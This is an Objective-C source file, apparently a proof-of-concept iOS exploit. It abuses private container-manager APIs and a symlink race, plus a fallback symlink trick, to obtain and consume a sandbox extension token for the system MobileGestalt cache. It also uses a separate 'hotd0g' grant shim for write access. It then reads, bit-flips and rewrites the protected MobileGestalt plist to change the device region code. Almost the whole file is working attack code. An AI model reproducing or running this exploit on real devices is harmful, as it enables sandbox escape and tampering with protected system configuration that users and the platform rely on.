// SPDX-License-Identifier: GPL-3.0-only
//
//  CacheTokenAccess.m
//  Splork

#import "CacheTokenAccess.h"
#import "Hotd0gShim.h"

#import <dlfcn.h>
#import <errno.h>
#import <pthread.h>
#import <stdarg.h>
#import <string.h>
#import <sys/stat.h>
#import <time.h>
#import <unistd.h>
#import <xpc/xpc.h>

static NSString *const kMGContainer =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache";
static NSString *const kMGCaches =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";
static NSString *const kMGPlist =
    @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist";
static NSString *const kMGAppGroupParent =
    @"/private/var/mobile/Containers/Shared/AppGroup";
static NSString *const kMGRemoteKey = @"h63QSdBCiT/z0WU6rdQv6Q";

static void MLog(NSMutableArray<NSString *> *lines, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void MLog(NSMutableArray<NSString *> *lines, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:arguments];
    va_end(arguments);
    NSLog(@"[cache] %@", line);
    fprintf(stdout, "[cache] %s\n", line.UTF8String ?: "");
    fflush(stdout);
    [lines addObject:line];
}

typedef struct {
    void *(*q_create)(void);
    void (*q_free)(void *);
    void (*set_class)(void *, uint64_t);
    void (*set_groups)(void *, xpc_object_t);
    void (*set_flags)(void *, uint64_t);
    void (*set_part)(void *, uint64_t);
    int (*q_iter)(void *, id);
    char *(*c_tok)(void *);
    const char *(*o_path)(void *);
    int64_t (*consume)(const char *);
    int (*release)(int64_t);
} MGAPI;

static MGAPI gAPI;
static BOOL gAPILoaded;
static NSLock *gAcquireLock;

static NSLock *MGLock(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gAcquireLock = [NSLock new]; });
    return gAcquireLock;
}

static BOOL MGLoadAPI(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        memset(&gAPI, 0, sizeof(gAPI));
        void *library = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (library) {
            gAPI.q_create = dlsym(library, "container_query_create");
            gAPI.q_free = dlsym(library, "container_query_free");
            gAPI.set_class = dlsym(library, "container_query_set_class");
            gAPI.set_groups = dlsym(library, "container_query_set_group_identifiers");
            gAPI.set_flags = dlsym(library, "container_query_operation_set_flags");
            gAPI.set_part = dlsym(library, "container_query_operation_set_part");
            gAPI.q_iter = dlsym(library, "container_query_iterate_results_sync");
            gAPI.c_tok = dlsym(library, "container_copy_sandbox_token");
            gAPI.o_path = dlsym(library, "container_object_get_path");
        }
        gAPI.consume = dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        gAPI.release = dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        gAPILoaded = gAPI.q_create && gAPI.q_free && gAPI.set_class && gAPI.set_groups &&
                     gAPI.set_flags && gAPI.set_part && gAPI.q_iter && gAPI.c_tok &&
                     gAPI.o_path && gAPI.consume;
    });
    return gAPILoaded;
}

static double MGNowUs(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec * 1e6 + (double)ts.tv_nsec / 1e3;
}

static xpc_object_t MGXPCArray(NSArray<NSString *> *groups) {
    xpc_object_t array = xpc_array_create(NULL, 0);
    for (NSString *group in groups) {
        xpc_array_append_value(array, xpc_string_create(group.UTF8String));
    }
    return array;
}

static NSString *MGTokenPath(NSString *token) {
    for (NSString *piece in [token componentsSeparatedByString:@";"]) {
        if ([piece hasPrefix:@"/"]) return piece;
    }
    return @"";
}

static NSArray<NSString *> *MGQuery(NSString *group, uint64_t part, uint64_t flags,
                                    NSArray<NSString *> * _Nullable * _Nullable tokensOut) {
    if (!MGLoadAPI()) return @[];
    void *query = gAPI.q_create();
    if (!query) return @[];
    gAPI.set_class(query, 7);
    gAPI.set_groups(query, MGXPCArray(@[group]));
    gAPI.set_part(query, part);
    gAPI.set_flags(query, flags);
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableArray<NSString *> *tokens = [NSMutableArray array];
    gAPI.q_iter(query, ^int(void *object) {
        const char *path = gAPI.o_path ? gAPI.o_path(object) : NULL;
        [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
        char *token = gAPI.c_tok ? gAPI.c_tok(object) : NULL;
        if (token) {
            [tokens addObject:[NSString stringWithUTF8String:token]];
            free(token);
        } else {
            [tokens addObject:@""];
        }
        return 1;
    });
    gAPI.q_free(query);
    if (tokensOut) *tokensOut = [tokens copy];
    return [paths copy];
}

static NSString * _Nullable MGContainerPath(NSString *group) {
    NSArray<NSString *> *paths = MGQuery(group, 0, 0x900000001ULL, nil);
    NSString *path = paths.count ? paths.firstObject : nil;
    if (!path.length) {
        path = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group].path;
    }
    return path.length ? path : nil;
}

static void MGEnsureRealCaches(NSString *container) {
    if (!container.length) return;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    mkdir(library.fileSystemRepresentation, 0755);
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    } else if (!S_ISDIR(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
        mkdir(caches.fileSystemRepresentation, 0755);
    }
}

static BOOL MGEnterCachesSymlink(NSString *container, NSString **backupOut, NSMutableArray<NSString *> *lines) {
    if (!container.length) return NO;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    mkdir(library.fileSystemRepresentation, 0755);
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [caches stringByAppendingString:@".mgpoc_bak"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (lstat(backup.fileSystemRepresentation, &st) == 0) {
        NSString *old = [library stringByAppendingPathComponent:
                         [NSString stringWithFormat:@".mgpoc_oldbak_%d_%d", getpid(), (int)(MGNowUs() / 1000) % 1000000]];
        rename(backup.fileSystemRepresentation, old.fileSystemRepresentation);
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    } else if (!S_ISDIR(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
        mkdir(caches.fileSystemRepresentation, 0755);
    }
    if (rename(caches.fileSystemRepresentation, backup.fileSystemRepresentation) != 0) {
        MLog(lines, @"legacy caches rename errno=%d", errno);
        return NO;
    }
    if (symlink(kMGCaches.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        MLog(lines, @"legacy caches symlink errno=%d", errno);
        rename(backup.fileSystemRepresentation, caches.fileSystemRepresentation);
        return NO;
    }
    if (backupOut) *backupOut = backup;
    return YES;
}

static void MGRestoreCachesSymlink(NSString *container, NSString *backup) {
    if (!container.length) return;
    NSString *library = [container stringByAppendingPathComponent:@"Library"];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        unlink(caches.fileSystemRepresentation);
    }
    if (backup.length && lstat(backup.fileSystemRepresentation, &st) == 0) {
        rename(backup.fileSystemRepresentation, caches.fileSystemRepresentation);
    } else if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        mkdir(caches.fileSystemRepresentation, 0755);
    }
}

static NSArray<NSString *> *MGUsableAppGroups(void) {
    NSMutableArray<NSString *> *signedGroups = [NSMutableArray array];
    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY | RTLD_LOCAL);
    if (security) {
        typedef CFTypeRef (*CreateTask)(CFAllocatorRef);
        typedef CFTypeRef (*CopyEntitlement)(CFTypeRef, CFStringRef, CFErrorRef *);
        CreateTask create = (CreateTask)dlsym(security, "SecTaskCreateFromSelf");
        CopyEntitlement copy = (CopyEntitlement)dlsym(security, "SecTaskCopyValueForEntitlement");
        if (create && copy) {
            CFTypeRef task = create(NULL);
            if (task) {
                CFTypeRef value = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
                if (value) {
                    if (CFGetTypeID(value) == CFArrayGetTypeID()) {
                        for (id group in (__bridge NSArray *)value) {
                            if ([group isKindOfClass:NSString.class]) [signedGroups addObject:group];
                        }
                    }
                    CFRelease(value);
                }
                CFRelease(task);
            }
        }
        dlclose(security);
    }
    if (!signedGroups.count) {
        NSData *profile = [NSData dataWithContentsOfFile:
                           [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"]];
        if (profile.length) {
            NSString *raw = [[NSString alloc] initWithData:profile encoding:NSISOLatin1StringEncoding];
            NSRange key = [raw rangeOfString:@"<key>com.apple.security.application-groups</key>"];
            if (key.location != NSNotFound) {
                NSRange array = [raw rangeOfString:@"<array>" options:0 range:NSMakeRange(key.location, raw.length - key.location)];
                NSRange end = [raw rangeOfString:@"</array>" options:0 range:NSMakeRange(array.location, raw.length - array.location)];
                if (array.location != NSNotFound && end.location != NSNotFound) {
                    NSString *sub = [raw substringWithRange:NSMakeRange(array.location, end.location - array.location)];
                    NSRegularExpression *regex = [NSRegularExpression regularExpressionWithPattern:@"<string>([^<]+)</string>" options:0 error:nil];
                    for (NSTextCheckingResult *match in [regex matchesInString:sub options:0 range:NSMakeRange(0, sub.length)]) {
                        [signedGroups addObject:[sub substringWithRange:[match rangeAtIndex:1]]];
                    }
                }
            }
        }
    }
    NSMutableArray<NSString *> *usable = [NSMutableArray array];
    for (NSString *group in signedGroups) {
        if ([group hasPrefix:@"group."] &&
            [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group]) {
            [usable addObject:group];
        }
    }
    return usable;
}

static BOOL MGTestParentWrite(NSMutableArray<NSString *> *lines) {
    NSString *test = [kMGAppGroupParent stringByAppendingPathComponent:
                      [NSString stringWithFormat:@".mgpoc_perm_%d", getpid()]];
    unlink(test.fileSystemRepresentation);
    errno = 0;
    int result = symlink("/private/tmp", test.fileSystemRepresentation);
    int code = errno;
    unlink(test.fileSystemRepresentation);
    MLog(lines, @"parentWrite symlink=%d errno=%d", result == 0 ? 0 : code, code);
    return result == 0;
}

#pragma mark - race query thread

static NSString *gRaceGroup;
static uint64_t gRaceFlags;
static volatile int gRaceGo;
static volatile double gRaceStart;
static volatile double gRaceEnd;
static NSArray<NSString *> *gRacePaths;
static NSArray<NSString *> *gRaceTokens;
static int gRaceCount;

static void *MGQueryThread(void *argument) {
    (void)argument;
    @autoreleasepool {
        NSMutableArray<NSString *> *paths = [NSMutableArray array];
        NSMutableArray<NSString *> *tokens = [NSMutableArray array];
        void *query = gAPI.q_create();
        if (!query) {
            gRacePaths = @[];
            gRaceTokens = @[];
            gRaceCount = 0;
            return NULL;
        }
        gAPI.set_class(query, 7);
        gAPI.set_groups(query, MGXPCArray(@[gRaceGroup]));
        gAPI.set_part(query, 3);
        gAPI.set_flags(query, gRaceFlags);
        gRaceStart = MGNowUs();
        gRaceGo = 1;
        gAPI.q_iter(query, ^int(void *object) {
            const char *path = gAPI.o_path ? gAPI.o_path(object) : NULL;
            [paths addObject:path ? [NSString stringWithUTF8String:path] : @""];
            char *token = gAPI.c_tok ? gAPI.c_tok(object) : NULL;
            if (token) {
                [tokens addObject:[NSString stringWithUTF8String:token]];
                free(token);
            } else {
                [tokens addObject:@""];
            }
            return 1;
        });
        gRaceEnd = MGNowUs();
        gRacePaths = [paths copy];
        gRaceTokens = [tokens copy];
        gRaceCount = (int)paths.count;
        gAPI.q_free(query);
    }
    return NULL;
}

static int64_t MGRaceTokenForGroup(NSString *group, NSMutableArray<NSString *> *lines,
                                   NSMutableDictionary<NSString *, id> *info) {
    NSString *container = MGContainerPath(group);
    MLog(lines, @"race group=%@ P=%@", group, container ?: @"-");
    if (!container.length) return -1;
    const uint64_t flags = 0xA300000000ULL; // includePath|includeInfo|includeCreator|type3
    for (int attempt = 0; attempt < 120; attempt++) {
        if (!container.length) {
            container = MGContainerPath(group);
            if (!container.length) break;
        }
        MGEnsureRealCaches(container);
        int delay = attempt * 2 + (int)arc4random_uniform(2);
        NSString *symbolic = [kMGAppGroupParent stringByAppendingPathComponent:
                              [NSString stringWithFormat:@".mgpoc_sw_%d_%d", getpid(), attempt]];
        NSString *temporary = [kMGAppGroupParent stringByAppendingPathComponent:
                               [NSString stringWithFormat:@".mgpoc_tp_%d_%d", getpid(), attempt]];
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);
        if (symlink(kMGContainer.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            MLog(lines, @"race attempt%d symlink failed errno=%d", attempt, errno);
            break;
        }
        gRaceGroup = group;
        gRaceFlags = flags;
        gRaceGo = 0;
        gRaceStart = 0;
        gRaceEnd = 0;
        gRacePaths = nil;
        gRaceTokens = nil;
        gRaceCount = -1;
        pthread_t thread;
        if (pthread_create(&thread, NULL, MGQueryThread, NULL) != 0) {
            MLog(lines, @"race attempt%d pthread_create failed", attempt);
            unlink(symbolic.fileSystemRepresentation);
            break;
        }
        while (!gRaceGo) usleep(50);
        double deadline = gRaceStart + delay;
        while (MGNowUs() < deadline) {}
        errno = 0;
        int moved = rename(container.fileSystemRepresentation, temporary.fileSystemRepresentation);
        int movedError = errno;
        int linked = -1;
        int linkError = 0;
        if (moved == 0) {
            errno = 0;
            linked = rename(symbolic.fileSystemRepresentation, container.fileSystemRepresentation);
            linkError = errno;
        }
        pthread_join(thread, NULL);
        if (linked == 0) {
            rename(container.fileSystemRepresentation, symbolic.fileSystemRepresentation);
            rename(temporary.fileSystemRepresentation, container.fileSystemRepresentation);
        } else if (moved == 0) {
            rename(temporary.fileSystemRepresentation, container.fileSystemRepresentation);
        }
        unlink(symbolic.fileSystemRepresentation);
        rmdir(temporary.fileSystemRepresentation);

        NSArray<NSString *> *paths = gRacePaths ?: @[];
        NSArray<NSString *> *tokens = gRaceTokens ?: @[];
        int count = gRaceCount;
        double duration = gRaceEnd - gRaceStart;
        int found = 0;
        NSString *mgToken = nil;
        NSString *prefix = [container stringByAppendingString:@"/"];
        for (NSUInteger index = 0; index < paths.count; index++) {
            NSString *path = paths[index];
            NSString *token = index < tokens.count ? tokens[index] : @"";
            if ([path isEqualToString:container] || [path hasPrefix:prefix]) found = 1;
            if ([token rangeOfString:@"systemgroup.com.apple.mobilegestaltcache"].location != NSNotFound) {
                mgToken = token;
            }
        }
        MLog(lines, @"race attempt%d D=%d dur=%.0fus cnt=%d found=%d r1=%d(e%d) r2=%d(e%d)",
             attempt, delay, duration, count, found, moved, movedError, linked, linkError);
        if (mgToken.length) {
            NSString *tokenPath = MGTokenPath(mgToken);
            MLog(lines, @"RACE WIN tokenPath=%@ tail=%@", tokenPath,
                 mgToken.length > 180 ? [mgToken substringFromIndex:mgToken.length - 180] : mgToken);
            if (![tokenPath hasPrefix:kMGCaches]) {
                MLog(lines, @"race token path mismatch");
                continue;
            }
            int64_t handle = gAPI.consume(mgToken.UTF8String);
            if (handle >= 0) {
                info[@"raceWin"] = @YES;
                info[@"attempts"] = @(attempt + 1);
                info[@"raceDelay"] = @(delay);
                info[@"tokenTail"] = mgToken.length > 200 ? [mgToken substringFromIndex:mgToken.length - 200] : mgToken;
                return handle;
            }
            MLog(lines, @"race consume failed handle=%lld errno=%d", (long long)handle, errno);
            return -1;
        }
        if (!found || count < 1) {
            NSString *orphan = [kMGAppGroupParent stringByAppendingPathComponent:
                                [NSString stringWithFormat:@".mgpoc_orphan_%d_%d", getpid(), attempt]];
            errno = 0;
            int hidden = rename(container.fileSystemRepresentation, orphan.fileSystemRepresentation);
            MLog(lines, @"race attempt%d verify-miss hide=%d errno=%d", attempt, hidden, errno);
            NSString *recovered = MGContainerPath(group);
            if (!recovered.length) break;
            container = recovered;
        }
    }
    return -1;
}

static int64_t MGLegacyTokenForGroup(NSString *group, NSMutableArray<NSString *> *lines,
                                     NSMutableDictionary<NSString *, id> *info) {
    NSString *container = MGContainerPath(group);
    if (!container.length) return -1;
    MGEnsureRealCaches(container);
    NSString *backup = nil;
    if (!MGEnterCachesSymlink(container, &backup, lines)) return -1;
    NSArray<NSString *> *tokens = nil;
    NSArray<NSString *> *paths = MGQuery(group, 3, 0x8100000000ULL, &tokens);
    NSString *token = (tokens.count && tokens.firstObject.length) ? tokens.firstObject : nil;
    MGRestoreCachesSymlink(container, backup);
    MLog(lines, @"legacy query group=%@ count=%lu tok=%d tail=%@", group,
         (unsigned long)paths.count, token ? 1 : 0,
         token.length ? (token.length > 180 ? [token substringFromIndex:token.length - 180] : token) : @"-");
    if (!token.length) return -1;
    NSString *tokenPath = MGTokenPath(token);
    if (![tokenPath hasPrefix:kMGCaches]) {
        MLog(lines, @"legacy token path mismatch: %@", tokenPath);
        return -1;
    }
    int64_t handle = gAPI.consume(token.UTF8String);
    if (handle < 0) {
        MLog(lines, @"legacy consume failed handle=%lld errno=%d", (long long)handle, errno);
        return -1;
    }
    info[@"legacyWin"] = @YES;
    info[@"tokenTail"] = token.length > 200 ? [token substringFromIndex:token.length - 200] : token;
    return handle;
}

/// Returns a consumed MobileGestalt Caches scope handle or -1. Caller releases it.
static int64_t MAAcquireToken(NSMutableArray<NSString *> *lines, NSMutableDictionary<NSString *, id> *info) {
    if (!MGLoadAPI()) {
        MLog(lines, @"container manager symbols unavailable");
        return -1;
    }
    NSArray<NSString *> *groups = MGUsableAppGroups();
    info[@"groups"] = groups;
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    BOOL needRace = (os.majorVersion > 27) || (os.majorVersion == 27 && os.minorVersion >= 3);
    info[@"os"] = [NSString stringWithFormat:@"%ld.%ld.%ld", (long)os.majorVersion, (long)os.minorVersion, (long)os.patchVersion];
    info[@"mode"] = needRace ? @"race" : @"legacy";
    MLog(lines, @"unified cache: os=%@ mode=%@ groups=%@", info[@"os"], info[@"mode"],
         groups.count ? [groups componentsJoinedByString:@","] : @"-");
    if (!groups.count) {
        MLog(lines, @"no usable signed App Group (sign with an App Group entitlement)");
        return -1;
    }
    NSString *group = groups.firstObject;
    info[@"group"] = group;

    BOOL canRace = NO;
    if (needRace) {
        if (!MGTestParentWrite(lines)) {
            NSDictionary *grant = hd_photos_grant(kMGAppGroupParent);
            BOOL ok = [grant[@"ok"] boolValue];
            info[@"parentGrant"] = @(ok);
            MLog(lines, @"hotd0g parent grant ok=%d token=%@ url=%@ error=%@", ok,
                 grant[@"tokenClass"] ?: @"-", grant[@"url"] ?: @"-", grant[@"error"] ?: @"-");
        }
        canRace = MGTestParentWrite(lines);
    }
    info[@"canRace"] = @(canRace);

    int64_t handle = -1;
    if (needRace && canRace) {
        for (NSString *candidate in groups) {
            handle = MGRaceTokenForGroup(candidate, lines, info);
            if (handle >= 0) break;
        }
    }
    if (handle < 0) {
        if (needRace) MLog(lines, @"race did not produce token; trying legacy symlink route");
        for (NSString *candidate in groups) {
            handle = MGLegacyTokenForGroup(candidate, lines, info);
            if (handle >= 0) break;
        }
    }
    if (handle < 0) {
        MLog(lines, @"MobileGestalt token acquisition failed");
        return -1;
    }
    BOOL writable = access(kMGCaches.fileSystemRepresentation, W_OK) == 0;
    info[@"cachesWritable"] = @(writable);
    MLog(lines, @"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
    return handle;
}

static void MGRelease(int64_t handle) {
    if (handle >= 0 && gAPI.release) gAPI.release(handle);
}

static NSData * _Nullable MGReadAllFD(int fd) {
    off_t size = lseek(fd, 0, SEEK_END);
    if (size < 0 || lseek(fd, 0, SEEK_SET) < 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)size];
    uint8_t *bytes = data.mutableBytes;
    size_t offset = 0;
    while (offset < (size_t)size) {
        ssize_t n = pread(fd, bytes + offset, (size_t)size - offset, (off_t)offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return nil;
        }
        if (n == 0) break;
        offset += (size_t)n;
    }
    data.length = offset;
    return data;
}

static BOOL MGPWriteAll(int fd, const void *buffer, size_t length) {
    const uint8_t *bytes = buffer;
    size_t offset = 0;
    while (offset < length) {
        ssize_t n = pwrite(fd, bytes + offset, length - offset, (off_t)offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return NO;
        }
        if (n == 0) return NO;
        offset += (size_t)n;
    }
    return YES;
}

static NSString *MGBackupPath(void) {
    NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return [documents stringByAppendingPathComponent:@"MGPoC-original.plist"];
}

static NSDictionary *MGFinish(NSMutableArray<NSString *> *lines, NSMutableDictionary<NSString *, id> *info, BOOL ok) {
    info[@"lines"] = [lines copy];
    info[@"ok"] = @(ok);
    return [info copy];
}

NSDictionary *hd_cache_read_info(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    int64_t handle = MAAcquireToken(lines, info);
    if (handle < 0) return MGFinish(lines, info, NO);
    NSData *data = [NSData dataWithContentsOfFile:kMGPlist];
    info[@"plistBytes"] = @(data.length ?: 0);
    MLog(lines, @"read MobileGestalt plist bytes=%lu", (unsigned long)data.length);
    if (data.length) {
        NSError *error = nil;
        id plist = [NSPropertyListSerialization propertyListWithData:data options:NSPropertyListImmutable format:NULL error:&error];
        if ([plist isKindOfClass:NSDictionary.class]) {
            NSDictionary *root = plist;
            NSDictionary *extra = [root[@"CacheExtra"] isKindOfClass:NSDictionary.class] ? root[@"CacheExtra"] : @{};
            info[@"cacheUUID"] = root[@"CacheUUID"] ?: @"";
            info[@"cacheExtraCount"] = @(extra.count);
            info[@"regionCode"] = extra[kMGRemoteKey] ?: @"";
            info[@"productType"] = extra[@"h9jDsbgj7xIVeIQ8S3/X3Q"] ?: @"";
            MLog(lines, @"CacheUUID=%@ CacheExtra=%lu region=%@ product=%@",
                 info[@"cacheUUID"], (unsigned long)extra.count, info[@"regionCode"], info[@"productType"]);
        } else {
            MLog(lines, @"plist parse failed: %@", error.localizedDescription ?: @"not a dictionary");
        }
    }
    MGRelease(handle);
    return MGFinish(lines, info, data.length > 0);
}

NSDictionary *hd_cache_rw_test(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    int64_t handle = MAAcquireToken(lines, info);
    if (handle < 0) return MGFinish(lines, info, NO);
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_RDWR);
    info[@"openRW"] = @(fd >= 0 ? 0 : errno);
    MLog(lines, @"open MobileGestalt plist O_RDWR fd=%d errno=%d", fd, errno);
    BOOL rwOK = NO;
    if (fd >= 0) {
        NSData *original = MGReadAllFD(fd);
        info[@"origLen"] = @(original.length ?: 0);
        if (original.length) {
            BOOL w1 = MGPWriteAll(fd, original.bytes, original.length);
            if (w1) fsync(fd);
            NSData *back1 = MGReadAllFD(fd);
            BOOL same = [back1 isEqualToData:original];
            NSMutableData *mutated = [original mutableCopy];
            ((uint8_t *)mutated.mutableBytes)[0] ^= 0x01;
            BOOL w2 = MGPWriteAll(fd, mutated.bytes, mutated.length);
            if (w2) fsync(fd);
            NSData *back2 = MGReadAllFD(fd);
            BOOL changed = back2.length == original.length && back2.length > 0 &&
                           memcmp(back2.bytes, original.bytes, original.length) != 0;
            BOOL w3 = MGPWriteAll(fd, original.bytes, original.length);
            if (w3) fsync(fd);
            NSData *back3 = MGReadAllFD(fd);
            BOOL restored = [back3 isEqualToData:original];
            info[@"writeSameOK"] = @(w1 && same);
            info[@"mutateOK"] = @(w2 && changed);
            info[@"restoreOK"] = @(w3 && restored);
            rwOK = (w1 && same && w2 && changed && w3 && restored);
            MLog(lines, @"rw writeSame=%d mutate=%d restore=%d", (w1 && same), (w2 && changed), (w3 && restored));
        }
        close(fd);
    }
    MGRelease(handle);
    return MGFinish(lines, info, rwOK);
}

NSDictionary *hd_cache_write_region(NSString *code) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    if (![code isKindOfClass:NSString.class] || !code.length) {
        MLog(lines, @"region code is empty");
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireToken(lines, info);
    if (handle < 0) return MGFinish(lines, info, NO);
    NSData *original = [NSData dataWithContentsOfFile:kMGPlist];
    if (!original.length) {
        MLog(lines, @"cannot read MobileGestalt plist");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    NSString *backupPath = MGBackupPath();
    if (![NSFileManager.defaultManager fileExistsAtPath:backupPath]) {
        BOOL saved = [original writeToFile:backupPath options:NSDataWritingAtomic error:nil];
        MLog(lines, @"backup original (%lu bytes) -> %@ ok=%d", (unsigned long)original.length, backupPath, saved);
    }
    NSError *error = nil;
    id plist = [NSPropertyListSerialization propertyListWithData:original options:NSPropertyListMutableContainersAndLeaves format:NULL error:&error];
    if (![plist isKindOfClass:NSDictionary.class] ||
        ![((NSDictionary *)plist)[@"CacheExtra"] isKindOfClass:NSDictionary.class]) {
        MLog(lines, @"MobileGestalt plist has no CacheExtra dictionary: %@", error.localizedDescription ?: @"");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    NSMutableDictionary *root = [plist mutableCopy];
    NSMutableDictionary *extra = [root[@"CacheExtra"] mutableCopy];
    extra[kMGRemoteKey] = code;
    root[@"CacheExtra"] = extra;
    NSData *updated = [NSPropertyListSerialization dataWithPropertyList:root
                                                                 format:NSPropertyListBinaryFormat_v1_0
                                                                options:0 error:&error];
    if (!updated.length) {
        MLog(lines, @"plist encode failed: %@", error.localizedDescription ?: @"");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
    int openError = errno;
    MLog(lines, @"open MobileGestalt plist O_WRONLY|O_TRUNC fd=%d errno=%d", fd, openError);
    BOOL wrote = NO;
    if (fd >= 0) {
        wrote = MGPWriteAll(fd, updated.bytes, updated.length);
        if (wrote) fsync(fd);
        close(fd);
    }
    BOOL verified = NO;
    if (wrote) {
        NSData *readback = [NSData dataWithContentsOfFile:kMGPlist];
        id check = readback.length ? [NSPropertyListSerialization propertyListWithData:readback options:NSPropertyListImmutable format:NULL error:nil] : nil;
        NSString *value = [check isKindOfClass:NSDictionary.class] &&
                          [((NSDictionary *)check)[@"CacheExtra"] isKindOfClass:NSDictionary.class]
                              ? ((NSDictionary *)check)[@"CacheExtra"][kMGRemoteKey] : nil;
        verified = [value isEqualToString:code];
        MLog(lines, @"write %lu bytes, readback region=%@ verified=%d", (unsigned long)updated.length, value ?: @"-", verified);
    }
    if (!verified) {
        MLog(lines, @"write failed; restoring original bytes");
        int restoreFD = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
        if (restoreFD >= 0) {
            MGPWriteAll(restoreFD, original.bytes, original.length);
            fsync(restoreFD);
            close(restoreFD);
        }
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    info[@"regionCode"] = code;
    MGRelease(handle);
    return MGFinish(lines, info, YES);
}

NSDictionary *hd_cache_restore_backup(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    NSString *backupPath = MGBackupPath();
    NSData *original = [NSData dataWithContentsOfFile:backupPath];
    if (!original.length) {
        MLog(lines, @"no backup at %@", backupPath);
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireToken(lines, info);
    if (handle < 0) return MGFinish(lines, info, NO);
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
    int openError = errno;
    MLog(lines, @"restore backup (%lu bytes) open fd=%d errno=%d", (unsigned long)original.length, fd, openError);
    BOOL wrote = NO;
    if (fd >= 0) {
        wrote = MGPWriteAll(fd, original.bytes, original.length);
        if (wrote) fsync(fd);
        close(fd);
    }
    NSData *readback = [NSData dataWithContentsOfFile:kMGPlist];
    BOOL verified = wrote && [readback isEqualToData:original];
    MLog(lines, @"restore readback verified=%d", verified);
    MGRelease(handle);
    return MGFinish(lines, info, verified);
}
